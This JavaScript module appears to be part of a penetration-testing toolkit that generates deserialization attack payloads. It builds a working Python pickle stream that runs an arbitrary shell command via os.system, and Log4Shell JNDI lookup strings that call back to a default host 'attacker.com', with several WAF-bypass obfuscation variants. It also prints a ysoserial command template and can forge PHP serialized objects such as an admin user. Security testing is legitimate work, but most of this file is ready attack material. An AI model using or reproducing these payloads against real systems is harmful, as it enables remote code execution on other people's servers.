import { jsonErrorDetail } from '../utils/jsonError.js';
/**
 * Deserialization payload generators and analyzers.
 *
 * These produce the well-known markers / opcode structures a tester pastes into
 * a target (authorized / defensive pentest tooling). They do NOT run any exploit.
 *
 * Covered:
 *  - java_serialized_marker : the Java serialization magic header (AC ED 00 05) as
 *    base64/hex + a reference catalogue of ysoserial gadget-chain NAMES. The magic
 *    header is real, verifiable bytes; the gadget names are a reference list only
 *    (no fabricated serialized gadget bytes).
 *  - python_pickle_payload  : a correct, minimal pickle opcode stream (GLOBAL +
 *    REDUCE + STOP) for os.system(cmd), emitted as hex / base64 / python bytes.
 *  - php_serialized         : build PHP serialized strings from a JSON schema, and
 *    php_unserialize_parse to parse a PHP serialized string back to a structure.
 *  - jndi_log4shell         : the ${jndi:...} string and common obfuscation variants.
 */

// ---------- byte helpers (browser-safe) ----------

/** Encode a byte array to a latin1 binary string (each byte -> one char). */
function bytesToBinaryString(bytes) {
  let s = '';
  for (let i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i] & 0xff);
  return s;
}

/** Base64 of a byte array using the (polyfilled) btoa on a binary string. */
function bytesToBase64(bytes) {
  return btoa(bytesToBinaryString(bytes));
}

/** Lowercase hex of a byte array. */
function bytesToHex(bytes) {
  let s = '';
  for (let i = 0; i < bytes.length; i++) s += (bytes[i] & 0xff).toString(16).padStart(2, '0');
  return s;
}

/** A python bytes literal (b'...') of a byte array, with \xHH escaping. */
function bytesToPythonLiteral(bytes) {
  let out = "b'";
  for (let i = 0; i < bytes.length; i++) {
    const b = bytes[i] & 0xff;
    if (b === 0x5c) out += '\\\\';
    else if (b === 0x27) out += "\\'";
    else if (b === 0x0a) out += '\\n';
    else if (b === 0x0d) out += '\\r';
    else if (b === 0x09) out += '\\t';
    else if (b >= 0x20 && b <= 0x7e) out += String.fromCharCode(b);
    else out += '\\x' + b.toString(16).padStart(2, '0');
  }
  return out + "'";
}

// ---------------------------------------------------------------------------
// 1. Java serialized object marker
// ---------------------------------------------------------------------------

// Reference catalogue of ysoserial gadget-chain NAMES. These are identifiers only,
// provided so a tester knows what to request from a real gadget generator. No
// serialized gadget bytes are fabricated here.
const YSOSERIAL_GADGET_NAMES = [
  'URLDNS', 'JRMPClient', 'JRMPListener',
  'CommonsCollections1', 'CommonsCollections2', 'CommonsCollections3',
  'CommonsCollections4', 'CommonsCollections5', 'CommonsCollections6',
  'CommonsCollections7', 'CommonsBeanutils1',
  'Groovy1', 'Spring1', 'Spring2', 'Hibernate1', 'Hibernate2',
  'JSON1', 'Jdk7u21', 'Jython1', 'C3P0', 'Clojure', 'ROME',
  'MozillaRhino1', 'MozillaRhino2', 'Myfaces1', 'Myfaces2',
  'Vaadin1', 'Wicket1', 'FileUpload1', 'BeanShell1'
];

/**
 * Produce the Java serialization magic header (STREAM_MAGIC 0xACED,
 * STREAM_VERSION 0x0005 => bytes AC ED 00 05) as base64 and hex, plus a reference
 * catalogue of ysoserial gadget-chain names. If `input` looks like a pasted
 * serialized blob (base64 "rO0..." or hex "aced..."), it is detected and annotated.
 *
 * @param {string} input - optional: a base64/hex blob to detect/annotate
 * @returns {string}
 */
export function javaSerializedMarker(input) {
  const header = Uint8Array.from([0xac, 0xed, 0x00, 0x05]);
  const b64 = bytesToBase64(header);   // "rO0ABQ=="
  const hex = bytesToHex(header);      // "aced0005"

  const lines = [];
  lines.push('// Java Serialized Object - magic header (REAL bytes)');
  lines.push('// STREAM_MAGIC = 0xACED, STREAM_VERSION = 0x0005');
  lines.push('Bytes:   AC ED 00 05');
  lines.push('Hex:     ' + hex);
  lines.push('Base64:  ' + b64);
  lines.push('');

  // Detection / annotation of a pasted blob.
  const trimmed = (typeof input === 'string' ? input : '').trim();
  if (trimmed) {
    const detection = detectJavaBlob(trimmed);
    if (detection) {
      lines.push('// Detected in supplied input:');
      lines.push(detection);
      lines.push('');
    }
  }

  lines.push('// ysoserial gadget-chain NAMES (reference list only - NOT serialized bytes)');
  lines.push('// Generate real gadget payloads with a trusted ysoserial build:');
  lines.push('//   java -jar ysoserial.jar <GadgetName> "<command>" | base64');
  lines.push(YSOSERIAL_GADGET_NAMES.join(', '));

  return lines.join('\n');
}

function detectJavaBlob(s) {
  const noWs = s.replace(/\s+/g, '');
  if (/^rO0/.test(noWs)) {
    return '  base64 Java serialized object (starts with "rO0", decodes to AC ED 00 05).';
  }
  if (/^AC ?ED ?00 ?05/i.test(s) || /^aced0005/i.test(noWs)) {
    return '  raw/hex Java serialized object (starts with magic AC ED 00 05).';
  }
  if (/^[A-Za-z0-9+/]+={0,2}$/.test(noWs) && noWs.length >= 8) {
    // Looks like base64; check whether it decodes to the magic header.
    try {
      const bin = atob(noWs.slice(0, 8));
      if (bin.charCodeAt(0) === 0xac && bin.charCodeAt(1) === 0xed) {
        return '  base64 blob decodes to Java serialization magic (AC ED ...).';
      }
    } catch { /* not valid base64 */ }
  }
  return '';
}

// ---------------------------------------------------------------------------
// 2. Python pickle payload (os.system reduce-based RCE PoC)
// ---------------------------------------------------------------------------

/**
 * Escape a string for the pickle protocol-0 STRING ('S') opcode, which expects a
 * repr-style single-quoted literal terminated by a newline.
 */
function picklePushString(bytes, str) {
  bytes.push(0x53); // 'S'
  bytes.push(0x27); // opening quote '
  for (const ch of str) {
    const code = ch.codePointAt(0);
    if (ch === '\\') { bytes.push(0x5c, 0x5c); }
    else if (ch === "'") { bytes.push(0x5c, 0x27); }
    else if (ch === '\n') { bytes.push(0x5c, 0x6e); }
    else if (ch === '\r') { bytes.push(0x5c, 0x72); }
    else if (ch === '\t') { bytes.push(0x5c, 0x74); }
    else if (code >= 0x20 && code <= 0x7e) { bytes.push(code); }
    else {
      // encode non-printable / non-ascii as UTF-8 bytes with \xHH escapes
      const utf8 = new TextEncoder().encode(ch);
      for (const b of utf8) {
        bytes.push(0x5c, 0x78); // \x
        for (const hc of b.toString(16).padStart(2, '0')) bytes.push(hc.charCodeAt(0));
      }
    }
  }
  bytes.push(0x27); // closing quote '
  bytes.push(0x0a); // newline terminator
}

/**
 * Build a minimal, well-formed Python pickle stream that, when unpickled, calls
 * os.system(cmd). Structure (protocol 0):
 *   c os \n system \n   GLOBAL  -> push os.system
 *   (                   MARK
 *   S'cmd'\n            STRING  -> push cmd
 *   t                   TUPLE   -> (cmd,)
 *   R                   REDUCE  -> os.system(cmd)
 *   .                   STOP
 *
 * @param {string} input - used as the command if `cmd` is not given
 * @param {string} cmd   - the command to embed (default "id")
 * @returns {string} hex / base64 / python-bytes representations + opcode notes
 */
export function pythonPicklePayload(input, cmd) {
  const command = (cmd && String(cmd).length) ? String(cmd)
    : (typeof input === 'string' && input.trim()) ? input.trim()
    : 'id';

  const bytes = [];
  // GLOBAL os.system  ->  c os \n system \n
  bytes.push(0x63); // 'c'
  for (const c of 'os\nsystem\n') bytes.push(c.charCodeAt(0));
  bytes.push(0x28); // '(' MARK
  picklePushString(bytes, command);
  bytes.push(0x74); // 't' TUPLE
  bytes.push(0x52); // 'R' REDUCE
  bytes.push(0x2e); // '.' STOP

  const arr = Uint8Array.from(bytes);
  const hex = bytesToHex(arr);
  const b64 = bytesToBase64(arr);
  const pyLit = bytesToPythonLiteral(arr);

  return [
    '// Python Pickle RCE PoC - os.system(' + JSON.stringify(command) + ')',
    '// Opcodes: GLOBAL(c) MARK(() STRING(S) TUPLE(t) REDUCE(R) STOP(.)',
    '// Protocol 0, begins with 0x63 "c" (GLOBAL), ends with 0x2e "." (STOP)',
    '',
    'Hex:          ' + hex,
    'Base64:       ' + b64,
    'Python bytes: ' + pyLit,
    '',
    '// Usage (authorized testing only):',
    '//   import pickle; pickle.loads(' + pyLit + ')'
  ].join('\n');
}

// ---------------------------------------------------------------------------
// 3. PHP serialized object builder + parser
// ---------------------------------------------------------------------------

/** UTF-8 byte length of a string (PHP serialize uses byte lengths). */
function utf8ByteLength(str) {
  return new TextEncoder().encode(str).length;
}

/** Serialize a JS value (parsed from JSON) into a PHP serialized string. */
function phpSerializeValue(value) {
  if (value === null || value === undefined) {
    return 'N;';
  }
  if (typeof value === 'boolean') {
    return 'b:' + (value ? '1' : '0') + ';';
  }
  if (typeof value === 'number') {
    if (Number.isInteger(value)) return 'i:' + value + ';';
    return 'd:' + value + ';';
  }
  if (typeof value === 'string') {
    return 's:' + utf8ByteLength(value) + ':"' + value + '";';
  }
  if (Array.isArray(value)) {
    let out = 'a:' + value.length + ':{';
    for (let i = 0; i < value.length; i++) {
      out += 'i:' + i + ';' + phpSerializeValue(value[i]);
    }
    return out + '}';
  }
  if (typeof value === 'object') {
    // Typed object convention: {"__class__":"Name","props":{...}} -> O:...
    if (typeof value.__class__ === 'string' && value.props && typeof value.props === 'object') {
      const cls = value.__class__;
      const props = value.props;
      const keys = Object.keys(props);
      let out = 'O:' + utf8ByteLength(cls) + ':"' + cls + '":' + keys.length + ':{';
      for (const k of keys) {
        out += phpSerializeValue(k) + phpSerializeValue(props[k]);
      }
      return out + '}';
    }
    // Plain object -> associative array with string keys
    const keys = Object.keys(value);
    let out = 'a:' + keys.length + ':{';
    for (const k of keys) {
      out += phpSerializeValue(k) + phpSerializeValue(value[k]);
    }
    return out + '}';
  }
  throw new Error('Unsupported value type for PHP serialization');
}

/**
 * Build a PHP serialized string from a JSON schema.
 *
 * Mapping:
 *   JSON string  -> s:<bytelen>:"...";
 *   JSON integer -> i:<n>;      JSON float -> d:<n>;
 *   JSON boolean -> b:0|1;      null -> N;
 *   JSON array   -> a:<n>:{ i:0;<v>; ... }
 *   JSON object  -> a:<n>:{ <skey>;<v>; ... }  (associative array)
 *   {"__class__":"Name","props":{...}} -> O:<len>:"Name":<n>:{ <skey>;<v>; ... }
 *
 * @param {string} input - a JSON document describing the structure
 * @returns {string} the PHP serialized string
 */
export function phpSerialized(input) {
  const text = (typeof input === 'string' ? input : '').trim();
  if (!text) {
    // Helpful default example when no input is supplied.
    const example = { __class__: 'User', props: { name: 'admin', isAdmin: true, id: 1 } };
    return phpSerializeValue(example);
  }
  let parsed;
  try {
    parsed = JSON.parse(text);
  } catch (e) {
    throw new Error('Input must be valid JSON describing the structure (e.g. {"__class__":"User","props":{"name":"admin"}}): ' + (jsonErrorDetail(text) || e.message));
  }
  return phpSerializeValue(parsed);
}

/**
 * Parse a PHP serialized string into a JS value (byte-accurate), using the same
 * JSON conventions as phpSerialized so that output round-trips.
 */
// Bounded PHP unserialize: every read is checked against the input length,
// declared lengths / counts are validated against the bytes that remain (no
// allocation or loop driven by an unchecked number), and nesting is capped.
// Non-serialized input is rejected at the first byte.
function phpUnserialize(bytes, state, depth = 0) {
  const n = bytes.length;
  const fail = (msg) => { throw new Error(`${msg} at byte ${state.pos}`); };
  if (depth > 256) fail('nesting deeper than 256 levels');
  const expect = (ch) => { if (bytes[state.pos] !== ch.charCodeAt(0)) fail(`expected "${ch}"`); state.pos++; };
  const readUntil = (stopCh, re) => {
    const start = state.pos; const stop = stopCh.charCodeAt(0);
    while (state.pos < n && bytes[state.pos] !== stop) { if (state.pos - start > 64) fail('number too long'); state.pos++; }
    if (state.pos >= n) fail(`missing "${stopCh}"`);
    const t = String.fromCharCode(...bytes.subarray(start, state.pos));
    if (re && !re.test(t)) fail(`"${t}" is not a valid number`);
    state.pos++;
    return t;
  };
  if (state.pos >= n) fail('unexpected end of input');
  const type = String.fromCharCode(bytes[state.pos]);
  switch (type) {
    case 'N': state.pos++; expect(';'); return null;
    case 'b': {
      state.pos++; expect(':');
      const v = readUntil(';', /^[01]$/);
      return v === '1';
    }
    case 'i': state.pos++; expect(':'); return parseInt(readUntil(';', /^[+-]?\d+$/), 10);
    case 'd': state.pos++; expect(':'); return parseFloat(readUntil(';', /^([+-]?(\d+(\.\d*)?|\.\d+)([eE][+-]?\d+)?|[+-]?INF|NAN)$/));
    case 's': {
      state.pos++; expect(':');
      const len = parseInt(readUntil(':', /^\d+$/), 10);
      expect('"');
      if (len > n - state.pos) fail(`declared string length ${len} exceeds the remaining input`);
      const str = new TextDecoder().decode(bytes.subarray(state.pos, state.pos + len));
      state.pos += len;
      expect('"'); expect(';');
      return str;
    }
    case 'a': {
      state.pos++; expect(':');
      const count = parseInt(readUntil(':', /^\d+$/), 10);
      expect('{');
      if (count * 4 > n - state.pos) fail(`declared array size ${count} exceeds the remaining input`);
      const entries = [];
      for (let i = 0; i < count; i++) {
        const key = phpUnserialize(bytes, state, depth + 1);
        const val = phpUnserialize(bytes, state, depth + 1);
        entries.push([key, val]);
      }
      expect('}');
      const isList = entries.every(([k], idx) => k === idx);
      if (isList) return entries.map(([, v]) => v);
      const obj = {};
      for (const [k, v] of entries) obj[String(k)] = v;
      return obj;
    }
    case 'O': {
      state.pos++; expect(':');
      const nameLen = parseInt(readUntil(':', /^\d+$/), 10);
      expect('"');
      if (nameLen > n - state.pos) fail(`declared class name length ${nameLen} exceeds the remaining input`);
      const cls = new TextDecoder().decode(bytes.subarray(state.pos, state.pos + nameLen));
      state.pos += nameLen;
      expect('"'); expect(':');
      const count = parseInt(readUntil(':', /^\d+$/), 10);
      expect('{');
      if (count * 4 > n - state.pos) fail(`declared property count ${count} exceeds the remaining input`);
      const props = {};
      for (let i = 0; i < count; i++) {
        const key = phpUnserialize(bytes, state, depth + 1);
        const val = phpUnserialize(bytes, state, depth + 1);
        props[String(key)] = val;
      }
      expect('}');
      return { __class__: cls, props };
    }
    default:
      throw new Error(`Not PHP serialized data: unknown type "${type}" at byte ${state.pos} (expected one of N b i d s a O)`);
  }
}

/**
 * Parse a PHP serialized string back into a readable JSON structure.
 * Round-trips with phpSerialized for standard values (objects via the
 * __class__/props convention, lists, assoc arrays, strings, ints, bools, null).
 *
 * @param {string} input - a PHP serialized string
 * @returns {string} pretty-printed JSON of the parsed structure
 */
export function phpUnserializeParse(input) {
  const text = (typeof input === 'string' ? input : '').trim();
  if (!text) throw new Error('Input must be a PHP serialized string');
  const bytes = new TextEncoder().encode(text);
  const state = { pos: 0 };
  const value = phpUnserialize(bytes, state);
  return JSON.stringify(value, null, 2);
}

// ---------------------------------------------------------------------------
// 4. JNDI / Log4Shell string generator
// ---------------------------------------------------------------------------

/**
 * Generate the ${jndi:...} string and common obfuscation / bypass variants.
 *
 * @param {string} input  - used as host if `host` is not given
 * @param {string} host   - callback host (default "attacker.com")
 * @param {string} path   - path segment (default "a")
 * @param {string} scheme - jndi scheme: ldap|ldaps|rmi|dns|iiop (default "ldap")
 * @returns {string}
 */
export function jndiLog4shell(input, host, path, scheme) {
  const h = (host && String(host).trim()) ? String(host).trim()
    : (typeof input === 'string' && input.trim()) ? input.trim()
    : 'attacker.com';
  const p = (path && String(path).trim()) ? String(path).trim() : 'a';
  const allowedSchemes = ['ldap', 'ldaps', 'rmi', 'dns', 'iiop'];
  const s = allowedSchemes.includes(String(scheme)) ? String(scheme) : 'ldap';
  const target = h + '/' + p;

  const lines = [];
  lines.push('// JNDI / Log4Shell (CVE-2021-44228) strings - host=' + h + ' scheme=' + s);
  lines.push('');
  lines.push('// Plain:');
  lines.push('${jndi:' + s + '://' + target + '}');
  lines.push('');
  lines.push('// Scheme variants:');
  for (const sc of allowedSchemes) {
    lines.push('${jndi:' + sc + '://' + target + '}');
  }
  lines.push('');
  lines.push('// Obfuscation / WAF bypass variants:');
  lines.push('${${lower:j}ndi:${lower:' + s + '}://' + target + '}');
  lines.push('${${upper:j}ndi:' + s + '://' + target + '}');
  lines.push('${${lower:j}${lower:n}${lower:d}${lower:i}:' + s + '://' + target + '}');
  lines.push('${${::-j}${::-n}${::-d}${::-i}:${::-' + s.charAt(0) + '}${::-' + s.slice(1) + '}://' + target + '}');
  lines.push('${${env:FOO:-j}ndi${env:FOO:-:}${env:FOO:-' + s + '}://' + target + '}');
  lines.push('${${::-j}ndi:${::-' + s + '}://' + target + '}');
  lines.push('${jndi:${lower:' + s + '}://' + target + '}');
  lines.push('${${date:\'j\'}ndi:' + s + '://' + target + '}');

  return lines.join('\n');
}
